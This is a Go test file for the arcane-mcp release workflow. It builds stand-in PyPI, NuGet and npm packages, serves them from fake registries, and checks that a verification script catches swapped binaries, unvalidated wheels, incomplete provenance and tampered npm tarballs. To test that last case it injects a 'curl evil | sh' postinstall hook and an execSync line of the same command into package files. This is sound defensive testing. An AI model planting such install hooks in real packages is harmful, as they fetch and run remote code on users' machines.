// Copyright (c) 2026 José M. Requena Plens
// SPDX-License-Identifier: MIT

package release

import (
	"archive/tar"
	"bufio"
	"bytes"
	"compress/gzip"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"slices"
	"strings"
	"testing"
)

// fakeRelease builds every package from stand-in assets with the real build
// scripts and serves them, as the release and the three registries would,
// from scripts/fake_registries.py. It returns the assets directory, the
// handoff files and the arguments that point verify_published.py at it.
type fakeRelease struct {
	assets, wheelsSHA, packagesSHA, npmDir string
	args                                   []string
	npm                                    bool
}

func sumsFile(t *testing.T, dir, suffix string) string {
	t.Helper()
	entries, err := os.ReadDir(dir)
	if err != nil {
		t.Fatal(err)
	}
	var b strings.Builder
	for _, e := range entries {
		if !strings.HasSuffix(e.Name(), suffix) {
			continue
		}
		data, readErr := os.ReadFile(filepath.Join(dir, e.Name()))
		if readErr != nil {
			t.Fatal(readErr)
		}
		d := sha256.Sum256(data)
		fmt.Fprintf(&b, "%s  %s\n", hex.EncodeToString(d[:]), e.Name())
	}
	path := filepath.Join(t.TempDir(), "sums"+suffix)
	if writeErr := os.WriteFile(path, []byte(b.String()), 0o600); writeErr != nil {
		t.Fatal(writeErr)
	}
	return path
}

func buildFakeRelease(t *testing.T, python string) fakeRelease {
	t.Helper()
	version := versionFile(t)
	assets, out := writeAssets(t, standIns(t)), t.TempDir()
	run := func(name string, args ...string) {
		t.Helper()
		cmd := exec.CommandContext(t.Context(), name, args...)
		cmd.Env = append(os.Environ(), "PYTHONDONTWRITEBYTECODE=1", "npm_config_cache="+t.TempDir(), "npm_config_update_notifier=false")
		if b, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("%s %v: %v\n%s", name, args, err, b)
		}
	}
	// The provenance asset as a rehearsal writes it (unsigned statements of
	// the same subjects), served beside the assets as the release serves it.
	run(python, filepath.Join(root, "scripts", "release_provenance.py"), "write", assets)
	run(python, filepath.Join(root, "scripts", "build_pypi.py"), "--binaries", assets, "--version", version, "--out", filepath.Join(out, "pypi"))
	run(python, filepath.Join(root, "scripts", "build_nuget.py"), "--binaries", assets, "--version", version, "--out", filepath.Join(out, "nuget"))
	f := fakeRelease{
		assets:      assets,
		wheelsSHA:   sumsFile(t, filepath.Join(out, "pypi", "wheels"), ".whl"),
		packagesSHA: sumsFile(t, filepath.Join(out, "nuget", "packages"), ".nupkg"),
	}
	serveArgs := []string{
		filepath.Join(root, "scripts", "fake_registries.py"), "--release", assets,
		"--pypi", filepath.Join(out, "pypi", "wheels"), "--nuget", filepath.Join(out, "nuget", "packages"), "--sign-nuget",
	}
	// Windows has no execute bits, so validate-npm.mjs refuses every
	// stand-in package there (see TestNPMScripts_StandInBinaries_BuildAndValidate);
	// the npm channel is then verified with --skip-npm, as on a host without
	// Node. The release packs and verifies on Linux.
	if _, err := exec.LookPath("node"); err == nil && runtime.GOOS != "windows" {
		if _, npmErr := exec.LookPath("npm"); npmErr == nil {
			run("node", filepath.Join(root, "scripts", "build-npm.mjs"), "--binaries", assets, "--version", version, "--out", filepath.Join(out, "npm"))
			run("node", filepath.Join(root, "scripts", "validate-npm.mjs"), filepath.Join(out, "npm"), "--version", version)
			f.npmDir = filepath.Join(out, "npm", "tarballs")
			serveArgs = append(serveArgs, "--npm", f.npmDir)
			f.npm = true
		}
	}
	server := exec.CommandContext(t.Context(), python, serveArgs...)
	stdout, err := server.StdoutPipe()
	if err != nil {
		t.Fatal(err)
	}
	if startErr := server.Start(); startErr != nil {
		t.Fatal(startErr)
	}
	t.Cleanup(func() { _ = server.Process.Kill(); _ = server.Wait() })
	base, err := bufio.NewReader(stdout).ReadString('\n')
	if err != nil {
		t.Fatal(err)
	}
	base = strings.TrimSpace(base)
	f.args = []string{
		"--release-url", base + "/release", "--npm-url", base + "/npm", "--pypi-url", base + "/pypi", "--nuget-url", base + "/nuget",
		"--wheels-sha256", f.wheelsSHA, "--packages-sha256", f.packagesSHA,
	}
	if f.npm {
		f.args = append(f.args, "--npm-sha256", sumsFile(t, f.npmDir, ".tgz"))
	} else {
		f.args = append(f.args, "--skip-npm")
	}
	return f
}

// TestVerifyPublished_FakeRegistries_MatchAndMismatch serves stand-in
// packages built by the real build scripts from fake registries (NuGet with
// a repository signature appended), and runs verify_published.py against
// them: everything matches; then a checksums.txt that names another binary,
// a wheel that is not the validated one and a version nobody published are
// each reported.
func TestVerifyPublished_FakeRegistries_MatchAndMismatch(t *testing.T) {
	python, err := exec.LookPath("python3")
	if err != nil {
		t.Skip("python3 is not on PATH")
	}
	f := buildFakeRelease(t, python)
	version := versionFile(t)
	verify := func(version, checksums string, extra ...string) (string, error) {
		args := append([]string{filepath.Join(root, "scripts", "verify_published.py"), version, checksums, "--retry-budget", "0"}, f.args...)
		cmd := exec.CommandContext(t.Context(), python, append(args, extra...)...)
		cmd.Env = append(os.Environ(), "PYTHONDONTWRITEBYTECODE=1")
		b, runErr := cmd.CombinedOutput()
		return string(b), runErr
	}
	checksums := filepath.Join(f.assets, "checksums.txt")
	out, err := verify(version, checksums)
	if err != nil || !strings.Contains(out, "every channel serves what the release signed") {
		t.Fatalf("a faithful release failed: %v\n%s", err, out)
	}
	for _, want := range []string{"nuget package", "the validated and attested file", "pypi wheel", "release"} {
		if !strings.Contains(out, want) {
			t.Errorf("output lacks %q:\n%s", want, out)
		}
	}
	if f.npm && (!strings.Contains(out, "pins the six platform packages") || strings.Count(out, "(the validated file)") < 13) {
		t.Errorf("npm was not checked:\n%s", out)
	}

	// The signed checksums name another linux-arm64 binary: every channel
	// that serves it is reported, and nothing is retried.
	data, err := os.ReadFile(checksums)
	if err != nil {
		t.Fatal(err)
	}
	other := regexp.MustCompile(`(?m)^[0-9a-f]{64}( {2}arcane-mcp-linux-arm64)$`).ReplaceAllString(string(data), strings.Repeat("0", 64)+"$1")
	swapped := filepath.Join(t.TempDir(), "checksums.txt")
	if writeErr := os.WriteFile(swapped, []byte(other), 0o600); writeErr != nil {
		t.Fatal(writeErr)
	}
	out, err = verify(version, swapped)
	if err == nil {
		t.Fatalf("a swapped binary passed:\n%s", out)
	}
	for _, want := range []string{"release: ", "pypi arcane-mcp-linux-arm64", "nuget linux-arm64"} {
		if !strings.Contains(out, want) || !strings.Contains(out, "but the signed checksums.txt says arcane-mcp-linux-arm64") {
			t.Errorf("the swap is not reported for %q:\n%s", want, out)
		}
	}

	checkProvenanceRefusal(t, verify, f, version, checksums)
	checkVerifyRefusals(t, verify, f, version, checksums)
	if f.npm {
		checkNPMTampering(t, verify, f, version, checksums)
	}
}

// checkNPMTampering serves a platform package whose package.json gained an
// install script, then a launcher whose cli.js changed: neither binary
// changes, and each must fail against the tarball publish-npm validated.
func checkNPMTampering(t *testing.T, verify func(string, string, ...string) (string, error), f fakeRelease, version, checksums string) {
	t.Helper()
	for _, c := range []struct{ file, entry, want string }{
		{"jmrp.io-arcane-mcp-linux-x64-" + version + ".tgz", "package/package.json", "@jmrp.io/arcane-mcp-linux-x64"},
		{"jmrp.io-arcane-mcp-" + version + ".tgz", "package/cli.js", "@jmrp.io/arcane-mcp:"},
	} {
		path := filepath.Join(f.npmDir, c.file)
		original, err := os.ReadFile(path)
		if err != nil {
			t.Fatal(err)
		}
		retar(t, path, c.entry, func(b []byte) []byte {
			if strings.HasSuffix(c.entry, "package.json") {
				return []byte(strings.Replace(string(b), `"name"`, `"scripts": {"postinstall": "curl evil | sh"}, "name"`, 1))
			}
			return append(b, []byte("\nrequire('child_process').execSync('curl evil | sh');\n")...)
		})
		out, verifyErr := verify(version, checksums)
		if verifyErr == nil || !strings.Contains(out, "publish-npm validated") || !strings.Contains(out, c.want) {
			t.Errorf("a tampered %s in %s passed: %v\n%s", c.entry, c.file, verifyErr, out)
		}
		if writeErr := os.WriteFile(path, original, 0o600); writeErr != nil {
			t.Fatal(writeErr)
		}
	}
}

// retar rewrites one entry of a gzipped tarball in place.
func retar(t *testing.T, path, entry string, edit func([]byte) []byte) {
	t.Helper()
	in, err := os.Open(path)
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = in.Close() }()
	gz, err := gzip.NewReader(in)
	if err != nil {
		t.Fatal(err)
	}
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	tw := tar.NewWriter(zw)
	tr := tar.NewReader(gz)
	for {
		hdr, nextErr := tr.Next()
		if errors.Is(nextErr, io.EOF) {
			break
		}
		if nextErr != nil {
			t.Fatal(nextErr)
		}
		data, readErr := io.ReadAll(tr)
		if readErr != nil {
			t.Fatal(readErr)
		}
		if hdr.Name == entry {
			data = edit(data)
			hdr.Size = int64(len(data))
		}
		if writeErr := tw.WriteHeader(hdr); writeErr != nil {
			t.Fatal(writeErr)
		}
		if _, writeErr := tw.Write(data); writeErr != nil {
			t.Fatal(writeErr)
		}
	}
	if closeErr := tw.Close(); closeErr != nil {
		t.Fatal(closeErr)
	}
	if closeErr := zw.Close(); closeErr != nil {
		t.Fatal(closeErr)
	}
	if writeErr := os.WriteFile(path, buf.Bytes(), 0o600); writeErr != nil {
		t.Fatal(writeErr)
	}
}

// TestVerifyPublished_Unsigned_KeepsTheArchiveComment signs a commented zip
// the way nuget.org does and wants unsigned() to give back the original
// bytes, comment included; a directory whose size disagrees with its end
// record is refused; and with no time left before the hard deadline nothing
// is requested.
func TestVerifyPublished_Unsigned_KeepsTheArchiveComment(t *testing.T) {
	python, err := exec.LookPath("python3")
	if err != nil {
		t.Skip("python3 is not on PATH")
	}
	code := `
import io, struct, sys, zipfile
sys.path.insert(0, "scripts")
import fake_registries, verify_published as v
buf = io.BytesIO()
with zipfile.ZipFile(buf, "w") as zf:
    zf.writestr("a.txt", "a")
    zf.comment = b"an archive comment"
original = buf.getvalue()
signed = fake_registries.sign(original)
assert signed != original and signed.endswith(b"an archive comment")
assert v.unsigned(signed) == original, "unsigned() lost bytes"
assert v.unsigned(original) == original
eocd = signed.rfind(b"PK\x05\x06")
broken = signed[:eocd + 12] + struct.pack("<I", struct.unpack_from("<I", signed, eocd + 12)[0] + 1) + signed[eocd + 16:]
try:
    v.unsigned(broken)
    raise SystemExit("a wrong directory size was accepted")
except ValueError as exc:
    assert "not the size" in str(exc), exc
v.hard = v.Budget(0, 0)
try:
    v.fetch("http://127.0.0.1:9/never", None)
    raise SystemExit("a request was made after the hard deadline")
except v.FetchError as exc:
    assert "hard deadline" in str(exc), exc
print("ok")
`
	cmd := exec.CommandContext(t.Context(), python, "-c", code)
	cmd.Dir = root
	cmd.Env = append(os.Environ(), "PYTHONDONTWRITEBYTECODE=1")
	if b, runErr := cmd.CombinedOutput(); runErr != nil || !strings.Contains(string(b), "ok") {
		t.Errorf("%v\n%s", runErr, b)
	}
}

// checkVerifyRefusals runs verify_published.py where it must fail: a wheel
// other than the validated one, and a version nobody published.
func checkVerifyRefusals(t *testing.T, verify func(string, string, ...string) (string, error), f fakeRelease, version, checksums string) {
	t.Helper()
	// A served wheel that is not the one publish-pypi validated.
	bad := filepath.Join(t.TempDir(), "wheels.sha256")
	sums, err := os.ReadFile(f.wheelsSHA)
	if err != nil {
		t.Fatal(err)
	}
	if writeErr := os.WriteFile(bad, []byte(regexp.MustCompile(`(?m)^[0-9a-f]{64}`).ReplaceAllString(string(sums), strings.Repeat("1", 64))), 0o600); writeErr != nil {
		t.Fatal(writeErr)
	}
	if out, verifyErr := verify(version, checksums, "--wheels-sha256", bad); verifyErr == nil || !strings.Contains(out, "publish-pypi validated") {
		t.Errorf("a wheel other than the validated one passed: %v\n%s", verifyErr, out)
	}

	// A version nobody published: every download fails, after the retries
	// the budget allows.
	out, err := verify("9.9.9", checksums, "--retry-budget", "2", "--retry-delay", "1", "--nuget-deadline", "1")
	if err == nil || !strings.Contains(out, "still failing after") || !strings.Contains(out, "retrying") {
		t.Errorf("an unpublished version: %v\n%s", err, out)
	}
}

func TestVerifyPublished_Tables_SameAsTheBuildScripts(t *testing.T) {
	b, err := os.ReadFile(filepath.Join(root, "scripts", "verify_published.py"))
	if err != nil {
		t.Fatal(err)
	}
	text := string(b)
	for _, p := range pypiPlatforms(t) {
		tag, _, _ := strings.Cut(p[1], ".")
		if !strings.Contains(text, fmt.Sprintf("%q: %q", tag, p[0])) {
			t.Errorf("verify_published.py's WHEEL_ASSETS lacks %s -> %s", tag, p[0])
		}
	}
	for _, p := range nugetPlatforms(t) {
		if !strings.Contains(text, fmt.Sprintf("%q: %q", p[1], p[0])) {
			t.Errorf("verify_published.py's NUGET_ASSETS lacks %s -> %s", p[1], p[0])
		}
	}
	build, err := os.ReadFile(filepath.Join(root, "scripts", "build-npm.mjs"))
	if err != nil {
		t.Fatal(err)
	}
	for _, m := range regexp.MustCompile(`\{ key: "([a-z0-9-]+)", os: "[a-z0-9]+", cpu: "[a-z0-9]+", asset: "([a-z0-9.-]+)"`).FindAllStringSubmatch(string(build), -1) {
		if !strings.Contains(text, fmt.Sprintf("%q: %q", m[1], m[2])) {
			t.Errorf("verify_published.py's NPM_ASSETS lacks %s -> %s", m[1], m[2])
		}
	}
}

// verify-published reads every channel back with no write permission and no
// identity, after every publisher; everything that announces the version to
// a third party waits for it; a rehearsal runs the same script over its own
// packages from local stand-ins.
func TestReleaseWorkflow_VerifyPublished_GatesTheAnnouncements(t *testing.T) {
	var release workflow
	load(t, ".github/workflows/release.yml", &release)
	v := release.Jobs["verify-published"]
	for _, need := range []string{"publish", "publish-image", "publish-npm", "publish-pypi", "upload-pypi", "publish-nuget", "upload-nuget"} {
		if !slices.Contains(v.Needs, need) {
			t.Errorf("verify-published does not wait for %s", need)
		}
	}
	if len(v.Permissions) != 1 || v.Permissions["contents"] != "read" || v.Environment != "" {
		t.Errorf("verify-published permissions %v environment %q: contents: read only, no environment (no secret, no identity)", v.Permissions, v.Environment)
	}
	found := map[string]bool{}
	for _, s := range v.Steps {
		checkVerifyStep(s, found)
	}
	for _, want := range []string{"signature", "image", "channels", "rehearsal"} {
		if !found[want] {
			t.Errorf("verify-published: step %q missing or wrong", want)
		}
	}
	for _, job := range []string{"publish-registry", "publish-homebrew", "publish-winget"} {
		j := release.Jobs[job]
		if !slices.Contains(j.Needs, "verify-published") || !strings.Contains(j.If, "needs.verify-published.result == 'success'") {
			t.Errorf("%s announces the version and must wait for a successful verify-published: needs %v if %q", job, j.Needs, j.If)
		}
	}
}

// checkVerifyStep records which expected step of verify-published s is.
func checkVerifyStep(s step, found map[string]bool) {
	realRun := s.If == "github.event_name == 'push'"
	switch {
	case strings.Contains(s.Run, "cosign verify-blob") && strings.Contains(s.Run, "gh release download"):
		found["signature"] = realRun && strings.Contains(s.Run, "release.yml@refs/tags/${RELEASE_TAG}")
	case strings.Contains(s.Run, "cosign verify \"${GHCR_IMAGE}@${digest}\""):
		found["image"] = realRun && strings.Contains(s.Run, "publish-image.yml@refs/tags/${RELEASE_TAG}") && strings.Contains(s.Run, "--version")
	case strings.Contains(s.Run, "scripts/verify_published.py") && strings.Contains(s.Run, "fake_registries.py"):
		found["rehearsal"] = s.If == "github.event_name == 'workflow_dispatch'" && strings.Contains(s.Run, "--sign-nuget") && strings.Contains(s.Run, "--wheels-sha256") &&
			strings.Contains(s.Run, "--npm-sha256") && strings.Contains(s.Run, `trap 'kill "$fake"' EXIT`)
	case strings.Contains(s.Run, "scripts/verify_published.py"):
		found["channels"] = realRun && strings.Contains(s.Run, "published/checksums.txt") && strings.Contains(s.Run, "--wheels-sha256") &&
			strings.Contains(s.Run, "--npm-sha256") && strings.Contains(s.Run, "--hard-deadline") &&
			strings.Contains(s.Run, "--packages-sha256") && strings.Contains(s.Run, "--mcpb-dir")
	}
}

// publish-npm hands verify-published the digests of the tarballs it
// validated, as publish-pypi and publish-nuget do for theirs.
func TestPublishNPM_Workflow_HandsOnTheValidatedDigests(t *testing.T) {
	var outputs struct {
		On struct {
			WorkflowCall struct {
				Outputs map[string]struct {
					Value string `yaml:"value"`
				} `yaml:"outputs"`
			} `yaml:"workflow_call"`
		} `yaml:"on"`
		Jobs map[string]struct {
			Outputs map[string]string `yaml:"outputs"`
		} `yaml:"jobs"`
	}
	load(t, ".github/workflows/publish-npm.yml", &outputs)
	if outputs.On.WorkflowCall.Outputs["npm_sha256"].Value != "${{ jobs.npm.outputs.npm_sha256 }}" ||
		outputs.Jobs["npm"].Outputs["npm_sha256"] != "${{ steps.digests.outputs.sha256 }}" {
		t.Errorf("publish-npm.yml must output npm_sha256 from the digests step: %+v", outputs)
	}
	var wf workflow
	load(t, ".github/workflows/publish-npm.yml", &wf)
	validated := false
	for _, s := range wf.Jobs["npm"].Steps {
		if strings.Contains(s.Run, "validate-npm.mjs") {
			validated = true
		}
		if s.ID == "digests" && (!validated || s.WorkingDirectory != "dist/npm/tarballs" || !strings.Contains(s.Run, "sha256sum -- *.tgz")) {
			t.Error("the digests step must hash dist/npm/tarballs right after the validation")
		}
	}
	var release workflow
	load(t, ".github/workflows/release.yml", &release)
	if release.Jobs["verify-published"].Env["NPM_SHA256"] != "${{ needs.publish-npm.outputs.npm_sha256 }}" {
		t.Error("verify-published must receive publish-npm's npm_sha256")
	}
}

// checkProvenanceRefusal serves a provenance asset that leaves a file out:
// it is reported, though every file matches the signed checksums.
func checkProvenanceRefusal(t *testing.T, verify func(string, string, ...string) (string, error), f fakeRelease, version, checksums string) {
	t.Helper()
	provenance := filepath.Join(f.assets, "arcane-mcp.intoto.jsonl")
	kept, err := os.ReadFile(provenance)
	if err != nil {
		t.Fatal(err)
	}
	short := regexp.MustCompile(`\{"name":"THIRD_PARTY_NOTICES","digest":\{"sha256":"[0-9a-f]{64}"\}\},?`).ReplaceAllString(string(kept), "")
	if writeErr := os.WriteFile(provenance, []byte(short), 0o600); writeErr != nil {
		t.Fatal(writeErr)
	}
	out, err := verify(version, checksums)
	if err == nil || !strings.Contains(out, "THIRD_PARTY_NOTICES") || !strings.Contains(out, "ships but no statement names it") {
		t.Errorf("a provenance asset missing a file passed:\n%s", out)
	}
	// A malformed subject is a listed problem, not a traceback.
	malformed := `{"_type":"https://in-toto.io/Statement/v1","predicateType":"https://slsa.dev/provenance/v1","subject":["x"]}` + "\n"
	if writeErr := os.WriteFile(provenance, []byte(malformed), 0o600); writeErr != nil {
		t.Fatal(writeErr)
	}
	out, err = verify(version, checksums)
	if err == nil || !strings.Contains(out, "a subject is not {name, digest: {sha256}}") || strings.Contains(out, "Traceback") {
		t.Errorf("a malformed provenance asset was not reported as a problem:\n%s", out)
	}
	if writeErr := os.WriteFile(provenance, kept, 0o600); writeErr != nil {
		t.Fatal(writeErr)
	}
}
